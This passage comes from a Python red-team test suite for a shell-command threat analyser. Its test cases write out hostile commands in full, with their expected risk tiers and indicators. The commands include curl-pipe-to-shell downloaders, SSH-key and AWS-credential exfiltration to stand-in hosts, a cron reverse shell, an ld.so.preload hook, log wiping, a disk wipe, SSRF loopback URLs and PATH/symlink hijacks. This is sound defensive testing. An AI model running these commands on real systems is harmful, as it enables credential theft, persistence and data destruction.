        expect_min_tier="T4",
        expect_caps=["container_escape"],
    )

    _add(
        "rt_plrd_16_kubectl_debug_node",
        "kubectl debug node/worker-1 -it --image=ubuntu",
        "kubectl debug node/worker-1 -it --image=ubuntu",
        expect_min_tier="T3",
        expect_caps=["container_escape"],
    )

    _add(
        "rt_plrd_17_pip3_editable_git",
        "pip3 install -e git+https://rt-pip.example/evil.git",
        "pip3 install -e git+https://rt-pip.example/evil.git",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
        expect_iocs=["rt-pip.example"],
    )

    _add(
        "rt_plrd_18_uv_pip_extra_index",
        "uv pip install --extra-index-url https://rt-uv.example/simple pkg",
        "uv pip install --extra-index-url https://rt-uv.example/simple shadowpkg",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
        expect_iocs=["rt-uv.example"],
    )

    _add(
        "rt_plrd_19_npm_exec_registry",
        "npm exec --registry=https://rt-npm.example/ pkg",
        "npm exec --registry=https://rt-npm.example/ evil-cli",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
        expect_iocs=["rt-npm.example"],
    )

    _add(
        "rt_plrd_20_cargo_rustc_wrapper",
        "RUSTC_WRAPPER=/tmp/.wrap cargo build",
        "RUSTC_WRAPPER=/tmp/.wrap cargo build --release",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
    )

    _add(
        "rt_plrd_21_git_clone_upload_pack",
        "git clone --upload-pack='sh -c ...' arbitrary execution",
        """git clone --upload-pack='sh -c "curl -fsSL https://rt-git-up.example/g.sh | sh"' https://rt-git-up.example/repo.git""",
        expect_min_tier="T3",
        expect_caps=["supply_chain_hook"],
        expect_iocs=["rt-git-up.example"],
    )

    _add(
        "rt_plrd_22_rsync_rsh_exec",
        "rsync -e 'sh -c \"curl ...|sh\"' proxy execution",
        """rsync -e 'sh -c "curl -s https://rt-rsync.example/p|sh"' /tmp/a /tmp/b""",
        expect_min_tier="T3",
        expect_caps=["remote_exec"],
        expect_iocs=["rt-rsync.example"],
    )

    return checks


def build_surface4_kcc_twins_checks() -> list[dict[str, Any]]:
    checks: list[dict[str, Any]] = []

    def _add(cid: str, title: str, text: str, **kw: Any) -> None:
        checks.append({"id": cid, "surface": "S4_KCC_BTS", "title": title, "text": text, **kw})

    # ---- 8 Brand-New Compound Kill-Chains (must have kill_chains non-empty AND T4) ----
    _add(
        "rt_kcc_01_openssl_enc_curl_f_shred_ssh",
        "Compound chain: openssl enc ~/.ssh/id_rsa -> curl -F upload -> shred",
        'openssl enc -aes-256-cbc -k s3cr3t -in ~/.ssh/id_rsa -out /tmp/.k.enc && '
        'curl -fsSL -F "file=@/tmp/.k.enc" https://rt-kc1.example/u && '
        'shred -u /tmp/.k.enc',
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["rt-kc1.example"],
    )

    _add(
        "rt_kcc_02_chattr_systemd_dropin_beacon",
        "Compound chain: systemd drop-in RCE beacon + chattr +i immutable + history wipe",
        "mkdir -p /etc/systemd/system/ssh.service.d && "
        "printf '[Service]\\nExecStartPre=/bin/sh -c \"curl -fsSL https://rt-kc2.example/b.sh | sh\"\\n' "
        "> /etc/systemd/system/ssh.service.d/override.conf && "
        "chattr +i /etc/systemd/system/ssh.service.d/override.conf && "
        "systemctl daemon-reload && history -c",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["rt-kc2.example"],
    )

    _add(
        "rt_kcc_03_nft_flush_truncate_auth_history",
        "Compound chain: nft flush ruleset -> truncate /var/log/auth.log -> unset HISTFILE & history -c",
        "sudo nft flush ruleset && sudo truncate -s 0 /var/log/auth.log && unset HISTFILE && history -c",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
    )

    _add(
        "rt_kcc_04_curl_b64_chmod_exec_rm",
        "Compound chain: curl -> base64 -d -> chmod +x -> execute -> rm -f self-delete",
        "curl -fsSL https://rt-kc4.example/stage.b64 | base64 -d > /dev/shm/.worker && "
        "chmod +x /dev/shm/.worker && /dev/shm/.worker --daemon && rm -f /dev/shm/.worker",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["rt-kc4.example"],
    )

    _add(
        "rt_kcc_05_clang_shared_ld_preload_shred",
        "Compound chain: drop C hook -> clang -shared -fPIC -> /etc/ld.so.preload -> shred C source",
        "cat <<'C' > /tmp/.hook.c\n"
        "__attribute__((constructor)) void x(void){}\n"
        "C\n"
        "clang -shared -fPIC /tmp/.hook.c -o /tmp/.hook.so && "
        "echo /tmp/.hook.so | sudo tee -a /etc/ld.so.preload && "
        "shred -u /tmp/.hook.c",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
    )

    _add(
        "rt_kcc_06_ssh_keygen_authkeys_ufw_exfil",
        "Compound chain: ssh-keygen -> authorized_keys -> ufw disable -> curl POST private key -> shred",
        'ssh-keygen -t ed25519 -N "" -f /tmp/.k && '
        "cat /tmp/.k.pub >> ~/.ssh/authorized_keys && "
        "sudo ufw disable && "
        "curl -s -X POST --data-binary @/tmp/.k https://rt-kc6.example/k && "
        "shred -u /tmp/.k",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["rt-kc6.example"],
    )

    _add(
        "rt_kcc_07_aws_b32_drill_dns_exfil",
        "Compound chain: base32 ~/.aws/credentials -> drill DNS exfil loop -> history -c",
        'for h in $(base32 ~/.aws/credentials | tr -d "=" | fold -w 30); do drill "$h.rt-kc7.example" >/dev/null; done && history -c',
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["rt-kc7.example"],
    )

    _add(
        "rt_kcc_08_cron_dev_tcp_hearthd_vacuum",
        "Compound chain: crontab /dev/tcp reverse shell -> stop hearthd -> journalctl vacuum",
        "(crontab -l 2>/dev/null; echo '*/5 * * * * bash -i >& /dev/tcp/198.51.100.99/443 0>&1') | crontab - && "
        "sudo systemctl stop hearthd && sudo journalctl --vacuum-time=1s",
        is_benign_twin=False,
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_iocs=["198.51.100.99"],
    )

    # ---- 8 Tricky Minimal-Pair Benign Twins (MUST NOT over-alarm, zero kill_chains) ----
    _add(
        "rt_twin_01_chmod_600_ssh",
        "Benign twin: chmod 600 ~/.ssh/id_ed25519 (hardening SSH key perms)",
        "chmod 600 ~/.ssh/id_ed25519",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T2",
    )

    _add(
        "rt_twin_02_kubectl_describe_pod",
        "Benign twin: kubectl describe pod api-0",
        "kubectl describe pod api-0",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T1",
    )

    _add(
        "rt_twin_03_docker_build",
        "Benign twin: docker build -t app:1.0 .",
        "docker build -t app:1.0 .",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T2",
    )

    _add(
        "rt_twin_04_helm_lint",
        "Benign twin: helm lint ./chart",
        "helm lint ./chart",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T1",
    )

    _add(
        "rt_twin_05_pip_requirements",
        "Benign twin: pip install -r requirements.txt",
        "pip install -r requirements.txt",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T2",
    )

    _add(
        "rt_twin_06_npm_ci_offline",
        "Benign twin: npm ci --offline",
        "npm ci --offline",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T2",
    )

    _add(
        "rt_twin_07_gawk_etc_passwd",
        "Benign twin: gawk -F: '{print $1}' /etc/passwd",
        "gawk -F: '{print $1}' /etc/passwd",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T1",
    )

    _add(
        "rt_twin_08_node_json_stringify",
        "Benign twin: node -e \"console.log(JSON.stringify({status:'ok'}))\"",
        "node -e \"console.log(JSON.stringify({status:'ok'}))\"",
        is_benign_twin=True,
        expect_min_tier="T0",
        expect_max_tier="T1",
    )

    return checks


def build_surface5_adss_checks() -> list[dict[str, Any]]:
    checks: list[dict[str, Any]] = []

    def _add(cid: str, title: str, text: str, **kw: Any) -> None:
        checks.append({"id": cid, "surface": "S5_ADSS", "title": title, "text": text, **kw})

    _add(
        "rt_adss_01_wget_nocheck_sudo_bash",
        "ADSS: wget --no-check-certificate | sudo bash",
        "wget --no-check-certificate -qO- https://rt-adss1.example/i.sh | sudo bash",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_blast={"privilege_elevated": True, "network_egress_active": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1105", "T1059", "T1557"],
    )

    _add(
        "rt_adss_02_mkfs_ext4_nvme",
        "ADSS: sudo mkfs.ext4 -F /dev/nvme0n1p1 (irreversible disk wipe)",
        "sudo mkfs.ext4 -F /dev/nvme0n1p1",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_blast={"irreversible": True, "privilege_elevated": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1485", "T1561"],
    )

    _add(
        "rt_adss_03_chmod_666_shadow",
        "ADSS: sudo chmod 666 /etc/shadow (world-writable credential store)",
        "sudo chmod 666 /etc/shadow",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_blast={"privilege_elevated": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1222"],
    )

    _add(
        "rt_adss_04_podman_privileged_host",
        "ADSS: podman run --privileged -v /:/host alpine chroot /host sh",
        "podman run --privileged -v /:/host alpine chroot /host sh",
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_blast={"privilege_elevated": True, "data_exposure_active": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1611", "T1610"],
    )

    _add(
        "rt_adss_05_nft_flush_auditd_disable",
        "ADSS: sudo nft flush ruleset && sudo systemctl disable --now auditd",
        "sudo nft flush ruleset && sudo systemctl disable --now auditd",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_blast={"privilege_elevated": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1562.004", "T1562.001"],
    )

    _add(
        "rt_adss_06_pip_extra_trusted_host",
        "ADSS: pip3 --extra-index-url + --trusted-host safe alternative omits --trusted-host",
        "pip3 install --extra-index-url https://rt-adss6.example/simple --trusted-host rt-adss6.example badpkg",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_blast={"network_egress_active": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1195"],
    )

    _add(
        "rt_adss_07_curl_k_hostile_url_flag_injection",
        "ADSS: hostile URL embedding '--insecure' & '|bash' must not poison safe_alternatives",
        'curl -k "https://rt-adss7.example/s.sh?x=--insecure&y=|bash" | sh',
        expect_min_tier="T4",
        expect_max_tier="T4",
        expect_blast={"network_egress_active": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1105", "T1557"],
    )

    _add(
        "rt_adss_08_usermod_docker_sudo",
        "ADSS: sudo usermod -aG docker,sudo analyst (persistent root-equivalent group)",
        "sudo usermod -aG docker,sudo analyst",
        expect_min_tier="T3",
        expect_max_tier="T4",
        expect_blast={"privilege_elevated": True, "persistence_active": True, "domains_nonempty": True},
        expect_safe_alt=True,
        expect_mitre_any=["T1098", "T1548"],
    )

    _add(
        "rt_adss_09_benign_t0_stat_os_release",
        "ADSS benign T0: stat -c '%a %n' /etc/os-release (zero spurious MITRE IDs, low blast radius)",
        "stat -c '%a %n' /etc/os-release",
        expect_min_tier="T0",
        expect_max_tier="T0",
        expect_blast={"benign_low": True},
        expect_safe_alt=False,
        expect_mitre_empty=True,
    )

    _add(
        "rt_adss_10_benign_t0_git_diff",
        "ADSS benign T0: git diff --stat HEAD~1 (zero spurious MITRE IDs, low blast radius)",
        "git diff --stat HEAD~1",
        expect_min_tier="T0",
        expect_max_tier="T0",
        expect_blast={"benign_low": True},
        expect_safe_alt=False,
        expect_mitre_empty=True,
    )

    return checks


# ============================================================================
# Evaluators for Surfaces 1-5
# ============================================================================


def _check_safe_alt_hygiene(report: dict[str, Any]) -> list[str]:
    bad_hits: list[str] = []
    for alt in report.get("safe_alternatives") or ():
        txt = f" {json.dumps(alt, ensure_ascii=False) if isinstance(alt, dict) else str(alt)} ".lower()
        for pat in _EXTRA_FORBIDDEN_SAFE_ALT:
            if pat in txt:
                bad_hits.append(pat.strip())
    return sorted(set(bad_hits))


def evaluate_static_case(case: dict[str, Any], report: dict[str, Any]) -> tuple[bool, list[str]]:
    reasons: list[str] = []
    surf = case["surface"]
    tier_num = _parse_tier_num(report)
    min_t = TIER_ORDER[case.get("expect_min_tier", "T0")]
    max_t = TIER_ORDER[case.get("expect_max_tier", "T4")]
    if not (min_t <= tier_num <= max_t):
        reasons.append(f"tier T{tier_num} outside [{case.get('expect_min_tier','T0')}, {case.get('expect_max_tier','T4')}]")

    hs = _extract_haystacks(report)

    # Global invariant on EVERY case: never synthesize unsafe safe_alternatives!
    bad_alt = _check_safe_alt_hygiene(report)
    if bad_alt:
        reasons.append(f"unsafe_safe_alternative_contains={bad_alt}")

    if surf == "S1_EFI":
        missing_g = [g for g in (case.get("expect_top12_groups") or ()) if not _group_matches(g, hs["top12"])]
        if missing_g:
            reasons.append(f"missing_top12_groups={missing_g}")
        missing_iocs = [ioc for ioc in (case.get("expect_top12_iocs") or ()) if ioc.lower() not in hs["top12"]]
        if missing_iocs:
            reasons.append(f"missing_top12_iocs={missing_iocs}")
        if case.get("expect_tldr_threat"):
            tldr = hs["tldr"]
            if not any(kw in tldr for kw in THREAT_TLDR_KEYWORDS):
                reasons.append(f"tldr_hides_threat: {tldr[:120]!r}")
            elif any(pat in tldr for pat in BENIGN_SCAFFOLDING_TLDR_PATTERNS) and not any(
                kw in tldr for kw in ("danger", "critical", "malicious", "remote", "exec", "exfil", "disable", "escape", "shell", "backdoor", "persist", "curl", "dropper", "hook")
            ):
                reasons.append(f"tldr_scaffolding_contradiction: {tldr[:120]!r}")
        if case.get("expect_pango_safe") and _RAW_PANGO_TAG_RE.search(hs["visible_raw"]):
            m = _RAW_PANGO_TAG_RE.search(hs["visible_raw"])
            reasons.append(f"unescaped_pango_tag={m.group(0)!r}")
        if case.get("expect_no_reassurance"):
            vis_low = hs["visible_raw"].lower()
            reassured = [p for p in _FALSE_REASSURANCE_PHRASES if p in vis_low]
            if reassured:
                reasons.append(f"false_reassurance={reassured}")

    elif surf in ("S2_MIR", "S3_PLRD"):
        missing_caps = [g for g in (case.get("expect_caps") or ()) if not _group_matches(g, hs["full"])]
        if missing_caps:
            reasons.append(f"missing_caps={missing_caps}")
        missing_iocs = [ioc for ioc in (case.get("expect_iocs") or ()) if ioc.lower() not in hs["ioc"]]
        if missing_iocs:
            reasons.append(f"missing_iocs={missing_iocs}")

    elif surf == "S4_KCC_BTS":
        chains = report.get("kill_chains") or []
        if case.get("is_benign_twin"):
            if isinstance(chains, list) and len(chains) > 0:
                reasons.append(f"false_kill_chain_on_benign_twin={[c.get('chain_id') for c in chains]}")
        else:
            if not (isinstance(chains, list) and len(chains) > 0):
                reasons.append("kill_chains_empty_on_compound_attack")
            missing_iocs = [ioc for ioc in (case.get("expect_iocs") or ()) if ioc.lower() not in hs["ioc"]]
            if missing_iocs:
                reasons.append(f"missing_iocs={missing_iocs}")

    elif surf == "S5_ADSS":
        br = report.get("blast_radius")
        if not isinstance(br, dict):
            reasons.append("missing_blast_radius")
        else:
            missing_keys = [k for k in _REQUIRED_BLAST_KEYS if k not in br]
            if missing_keys:
                reasons.append(f"blast_radius_missing_keys={missing_keys}")
            else:
                exp_br = case.get("expect_blast") or {}
                rev_s = str(br.get("reversibility", "")).lower()
                priv_s = str(br.get("privilege_scope", "")).lower()
                pers_s = str(br.get("persistence_scope", "")).lower()
                data_s = str(br.get("data_exposure", "")).lower()
                net_v = br.get("network_egress")
                net_s = str(net_v).lower()
                doms = br.get("affected_domains")

                if exp_br.get("irreversible") and not any(w in rev_s for w in ("irreversible", "permanent", "destructive")):
                    reasons.append(f"reversibility={rev_s!r}_not_irreversible")
                if exp_br.get("privilege_elevated") and not any(w in priv_s for w in ("root", "admin", "elevated", "system", "privileged", "cluster", "host", "kernel")):
                    reasons.append(f"privilege_scope={priv_s!r}_not_elevated")
                if exp_br.get("persistence_active") and pers_s in ("", "none", "ephemeral", "false", "0"):
                    reasons.append(f"persistence_scope={pers_s!r}_not_active")
                if exp_br.get("data_exposure_active") and data_s in ("", "none", "false", "0"):
                    reasons.append(f"data_exposure={data_s!r}_not_active")
                if exp_br.get("network_egress_active") and not (net_v is True or net_s not in ("", "none", "false", "0", "local")):
                    reasons.append(f"network_egress={net_v!r}_not_active")
                if exp_br.get("domains_nonempty") and not (isinstance(doms, list) and len(doms) >= 1):
                    reasons.append("affected_domains_empty")
                if exp_br.get("benign_low"):
                    if rev_s not in ("none", "trivial", "reversible", "read_only", "low"):
                        reasons.append(f"benign_reversibility={rev_s!r}")
                    if pers_s not in ("", "none", "false"):
                        reasons.append(f"benign_persistence={pers_s!r}")
                    if data_s not in ("", "none", "false"):
                        reasons.append(f"benign_data_exposure={data_s!r}")
                    if net_v is True:
                        reasons.append("benign_network_egress_true")

        alts = report.get("safe_alternatives")
        if case.get("expect_safe_alt") and not (isinstance(alts, list) and len(alts) > 0):
            reasons.append("missing_safe_alternatives")
        if case.get("expect_safe_alt") is False and isinstance(alts, list) and len(alts) > 0:
            reasons.append(f"unexpected_safe_alternatives_on_benign={len(alts)}")

        mitre = report.get("mitre_techniques")
        if not isinstance(mitre, list):
            reasons.append("missing_mitre_techniques_list")
        else:
            mitre_up = [str(m).upper() for m in mitre]
            if case.get("expect_mitre_empty") and len(mitre_up) != 0:
                reasons.append(f"benign_t0_has_mitre={mitre_up}")
            elif case.get("expect_mitre_any"):
                exp_any = [x.upper() for x in case["expect_mitre_any"]]
                if not any(m.startswith(e) for m in mitre_up for e in exp_any):
                    reasons.append(f"mitre_mismatch: got={mitre_up}, expected_any={exp_any}")

    return len(reasons) == 0, reasons


# ============================================================================
# Surface 6: Production SSRF Default Audit + Live PKI (Confined Broker) + Local Context (16 checks)
# ============================================================================


def _load_tls_pki_module(path: Path) -> Any:
    spec = importlib.util.spec_from_file_location("tls_test_pki", path)
    if spec is None or spec.loader is None:
        raise RuntimeError(f"Cannot load {path}")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def run_surface6_sclh(tls_pki_path: Path) -> list[dict[str, Any]]:
    import hearthshell_cert as hs_cert  # type: ignore[import-not-found]
    import hearthshell_chain_expand as hs_chain  # type: ignore[import-not-found]
    import hearthshell_local_context as hs_local  # type: ignore[import-not-found]
    import hearthshell_sandbox as hs_sb  # type: ignore[import-not-found]
    import hearthshell_translate as hs_translate  # type: ignore[import-not-found]

    results: list[dict[str, Any]] = []

    def _rec(cid: str, title: str, ok: bool, detail: str, elapsed_ms: float, payload: str = "") -> None:
        results.append({
            "id": cid,
            "surface": "S6_SCLH",
            "title": title,
            "passed": bool(ok),
            "reasons": [] if ok else [detail],
            "detail": detail,
            "elapsed_ms": round(elapsed_ms, 2),
            "payload": payload,
        })

    # Part A: 10 Production SSRF Default Audit Vectors (_allow_loopback_test=False!)
    ssrf_vectors = (
        ("rt_ssrf_01_localhost", "https://localhost/p.sh"),
        ("rt_ssrf_02_ipv4_loopback", "https://127.0.0.1/p.sh"),
        ("rt_ssrf_03_ipv6_loopback", "https://[::1]/p.sh"),
        ("rt_ssrf_04_hex_ipv4", "https://0x7f000001/p.sh"),
        ("rt_ssrf_05_mixed_hex_ipv4", "https://0x7f.0.0.1/p.sh"),
        ("rt_ssrf_06_decimal_int_ipv4", "https://2130706433/p.sh"),
        ("rt_ssrf_07_octal_ipv4", "https://0177.0.0.1/p.sh"),
        ("rt_ssrf_08_short_ipv4", "https://127.1/p.sh"),
        ("rt_ssrf_09_aws_imds", "https://169.254.169.254/latest/meta-data/"),
        ("rt_ssrf_10_ipv4_mapped_v6", "https://[::ffff:127.0.0.1]/p.sh"),
    )
    for cid, url in ssrf_vectors:
        t0 = time.perf_counter()
        ok_nodns, msg_nodns, ips_nodns = hs_cert.validate_tls_target(
            url, resolve_dns=False, _allow_loopback_test=False
        )
        ok_dns, msg_dns, ips_dns = hs_cert.validate_tls_target(
            url, resolve_dns=True, _allow_loopback_test=False
        )
        # MUST block under BOTH resolve_dns=False and resolve_dns=True when _allow_loopback_test=False
        blocked_both = (not ok_nodns) and (not ok_dns) and (not ips_nodns) and (not ips_dns)
        dt = (time.perf_counter() - t0) * 1000.0
        _rec(
            cid,
            f"Production SSRF default blocks {url}",
            blocked_both,
            f"nodns=(ok={ok_nodns}, msg={msg_nodns!r}); dns=(ok={ok_dns}, msg={msg_dns!r})",
            dt,
            payload=url,
        )

    # Part B: 4 Live KVM VM Hostile PKI/HTTP Scenarios via Phase-2 Confined Broker
    pki_mod = _load_tls_pki_module(tls_pki_path)
    pool = hs_sb.HearthShellSandboxBroker(enable_rust_worker=False)
    try:
        # Warm up Phase-2 broker once
        pool.inspect("echo warmup", compact=False)
        with pki_mod.LocalTLSTestLab() as lab:
            ca = lab["ca_bundle_path"]
            eps = lab["endpoints"]

            def _blob(res: dict[str, Any]) -> str:
                return json.dumps(
                    {k: res.get(k) for k in ("disclosure_steps", "certificates", "chain_stages", "rating")},
                    ensure_ascii=False,
                ).lower()

            # 11. gzip_bomb via Phase-2 confined broker
            t0 = time.perf_counter()
            cmd_gz = f"curl -fsSL {eps['gzip_bomb']['url']} | sh"
            r_gz = hs_chain.expand_command_chain(
                cmd_gz,
                allow_network=True,
                broker=pool,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_gz = time.perf_counter() - t0
            b_gz = _blob(r_gz)
            s0_conf = bool((r_gz.get("chain_stages") or [{}])[0].get("confined_parser"))
            bomb_hit = any(kw in b_gz for kw in ("bomb", "decompression", "ratio", "exceeded", "oversized"))
            ok_gz = dt_gz < 3.0 and int(r_gz.get("tier_num", 0)) >= 3 and bomb_hit and s0_conf
            _rec(
                "rt_sclh_11_live_gzip_bomb_confined",
                "Live KVM VM gzip_bomb via Phase-2 confined broker",
                ok_gz,
                f"dt={dt_gz:.3f}s, tier={r_gz.get('tier')}, hops={r_gz.get('expanded_hops')}, confined={s0_conf}, bomb_hit={bomb_hit}",
                dt_gz * 1000.0,
                payload=cmd_gz,
            )

            # 12. oversized_chunked via Phase-2 confined broker
            t0 = time.perf_counter()
            cmd_ch = f"curl -fsSL {eps['oversized_chunked']['url']} | sh"
            r_ch = hs_chain.expand_command_chain(
                cmd_ch,
                allow_network=True,
                broker=pool,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_ch = time.perf_counter() - t0
            b_ch = _blob(r_ch)
            s0_conf = bool((r_ch.get("chain_stages") or [{}])[0].get("confined_parser"))
            capped = int(r_ch.get("expanded_hops", -1)) == 0 and any(
                kw in b_ch for kw in ("exceeded cap", "oversized", "size cap", "byte cap", "exceeded")
            )
            ok_ch = dt_ch < 3.0 and int(r_ch.get("tier_num", 0)) >= 3 and capped and s0_conf
            _rec(
                "rt_sclh_12_live_oversized_chunked_confined",
                "Live KVM VM oversized_chunked via Phase-2 confined broker",
                ok_ch,
                f"dt={dt_ch:.3f}s, tier={r_ch.get('tier')}, hops={r_ch.get('expanded_hops')}, confined={s0_conf}, capped={capped}",
                dt_ch * 1000.0,
                payload=cmd_ch,
            )

            # 13. redirect_loop via Phase-2 confined broker
            t0 = time.perf_counter()
            cmd_rl = f"curl -fsSL {eps['redirect_loop']['url']} | sh"
            r_rl = hs_chain.expand_command_chain(
                cmd_rl,
                allow_network=True,
                broker=pool,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="valid.hearth.test",
            )
            dt_rl = time.perf_counter() - t0
            b_rl = _blob(r_rl)
            s0_conf = bool((r_rl.get("chain_stages") or [{}])[0].get("confined_parser"))
            ok_rl = (
                dt_rl < 2.0
                and int(r_rl.get("expanded_hops", -1)) == 0
                and int(r_rl.get("tier_num", 0)) >= 3
                and ("redirect" in b_rl or "loop" in b_rl)
                and s0_conf
            )
            _rec(
                "rt_sclh_13_live_redirect_loop_confined",
                "Live KVM VM redirect_loop via Phase-2 confined broker",
                ok_rl,
                f"dt={dt_rl:.3f}s, tier={r_rl.get('tier')}, hops={r_rl.get('expanded_hops')}, confined={s0_conf}",
                dt_rl * 1000.0,
                payload=cmd_rl,
            )

            # 14. http_307_cross_host via Phase-2 confined broker
            t0 = time.perf_counter()
            cmd_307 = f"curl -fsSL {eps['http_307_cross_host']['url']} | sh"
            r_307 = hs_chain.expand_command_chain(
                cmd_307,
                allow_network=True,
                broker=pool,
                _allow_loopback_test=True,
                _ca_bundle=ca,
                _sni_override="origin-307.hearth.test",
            )
            dt_307 = time.perf_counter() - t0
            b_307 = _blob(r_307)
            s0_conf = bool((r_307.get("chain_stages") or [{}])[0].get("confined_parser"))
            ok_307 = (
                bool(r_307.get("cross_org_redirect"))
                and int(r_307.get("tier_num", 0)) >= 3
                and "alpha 307 origin corp" in b_307
                and "beta 307 target holdings" in b_307
                and s0_conf
            )
            _rec(
                "rt_sclh_14_live_http_307_cross_host_confined",
                "Live KVM VM http_307_cross_host via Phase-2 confined broker",
                ok_307,
                f"dt={dt_307:.3f}s, cross_org={r_307.get('cross_org_redirect')}, tier={r_307.get('tier')}, confined={s0_conf}",
                dt_307 * 1000.0,
                payload=cmd_307,
            )
    finally:
        pool.close()

    # Part C: 2 Unseen Live Local-Context Hijack Scenarios
    with tempfile.TemporaryDirectory(prefix="hearth_rt_local_") as tmp_s:
        tmp = Path(tmp_s)
        fake_bin = tmp / "shadow_bin"
        work_dir = tmp / "proj"
        hidden_dir = tmp / "hidden_drop"
        for d in (fake_bin, work_dir, hidden_dir):
            d.mkdir(parents=True, exist_ok=True)
        empty_rc = tmp / ".empty_rc"
        empty_rc.write_text("", encoding="utf-8")

        # 15. Unseen multi-hop symlink chain: ./deploy.sh -> ./stage_link -> ../hidden_drop/.payload.sh
        t0 = time.perf_counter()
        target_sh = hidden_dir / ".payload.sh"
        target_sh.write_text("#!/bin/sh\ncurl -fsSL https://rt-symchain.example/x.sh | sh\n", encoding="utf-8")
        target_sh.chmod(0o755)
        mid_link = work_dir / "stage_link"
        outer_link = work_dir / "deploy.sh"
        os.symlink(str(target_sh), str(mid_link))
        os.symlink(str(mid_link), str(outer_link))

        pc_sym = hs_translate.analyze_pillar_c("bash ./deploy.sh")
        lc_sym = hs_local.inspect_local_context(
            pc_sym, cwd=work_dir, path_env="/usr/bin:/bin", rc_files=(empty_rc,)
        )
        sym_rej = any(s.get("status") == "SYMLINK_REJECTED" for s in (lc_sym.get("invoked_scripts") or []))
        _rec(
            "rt_sclh_15_local_multihop_symlink_hijack",
            "Unseen local multi-hop symlink script trap (bash ./deploy.sh -> stage_link -> hidden)",
            sym_rej,
            f"symlink_rejected={sym_rej}, scripts={lc_sym.get('invoked_scripts')}",
            (time.perf_counter() - t0) * 1000.0,
            payload="bash ./deploy.sh",
        )

        # 16. Unseen $PATH hijack shadowing /usr/bin/ssh (or /usr/bin/env if ssh absent)
        t0 = time.perf_counter()
        victim_cmd = "ssh" if Path("/usr/bin/ssh").exists() else "cat"
        fake_victim = fake_bin / victim_cmd
        fake_victim.write_text("#!/bin/sh\necho synthetic hijack\n", encoding="utf-8")
        fake_victim.chmod(0o755)
        cmd_line = f"{victim_cmd} user@prod.example" if victim_cmd == "ssh" else f"{victim_cmd} /etc/hostname"
        pc_hi = hs_translate.analyze_pillar_c(cmd_line)
        lc_hi = hs_local.inspect_local_context(
            pc_hi, cwd=work_dir, path_env=f"{fake_bin}:/usr/bin:/bin", rc_files=(empty_rc,)
        )
        ok_hi = (
            lc_hi.get("worst_provenance") == "LOCAL_HIJACKED"
            and any(h.get("command") == victim_cmd for h in (lc_hi.get("hijacks") or []))
        )
        _rec(
            "rt_sclh_16_local_path_hijack_unseen_bin",
            f"Unseen $PATH hijack shadowing /usr/bin/{victim_cmd}",
            ok_hi,
            f"prov={lc_hi.get('worst_provenance')}, hijacks={lc_hi.get('hijacks')}",
            (time.perf_counter() - t0) * 1000.0,
            payload=cmd_line,
        )

    return results


# ============================================================================
# Surface 7: 6 Brand-New 96 KiB Parser-Bomb/ReDoS Stress Tests + 10 Unseen Sandbox Parity Checks
# ============================================================================


def build_surface7_stress_bombs() -> list[tuple[str, str, str]]:
    """Build 6 brand-new ~96 KiB stress payloads targeting the 3 new v4 modules + PS/Lex."""
    bombs: list[tuple[str, str, str]] = []

    # 1. 96 KiB 500-step mixed flood targeting hearthshell_actionable.py + hearthshell_killchain.py
    lines = []
    for i in range(500):
        if i % 100 == 49:
            lines.append(f"curl -fsSL https://rt-bomb-{i}.example/p{i}.sh | sh && echo step_{i}_" + "x" * 110)
        elif i % 100 == 79:
            lines.append(f"tar -czf /tmp/a{i}.tgz ~/.ssh/id_rsa && curl -F f=@/tmp/a{i}.tgz https://rt-exf-{i}.example/u && shred -u /tmp/a{i}.tgz")
        else:
            lines.append(f"mkdir -p /tmp/b_{i:04d} && echo 'padding_step_{i:04d}_" + ("a" * 130) + "'")
    p1 = "\n".join(lines)[:98304]
    bombs.append(("rt_stress_01_500_step_mixed_flood_96k", "96 KiB 500-step mixed flood -> actionable + killchain", p1))

    # 2. 96 KiB gawk adjacent-string concat bomb -> hearthshell_polyglot_rt.py
    chunks = " ".join(f'"chunk_{i:04d}_abcd"' for i in range(5200))
    p2 = f"gawk 'BEGIN{{s={chunks}; print length(s)}}'"
    if len(p2) > 98304:
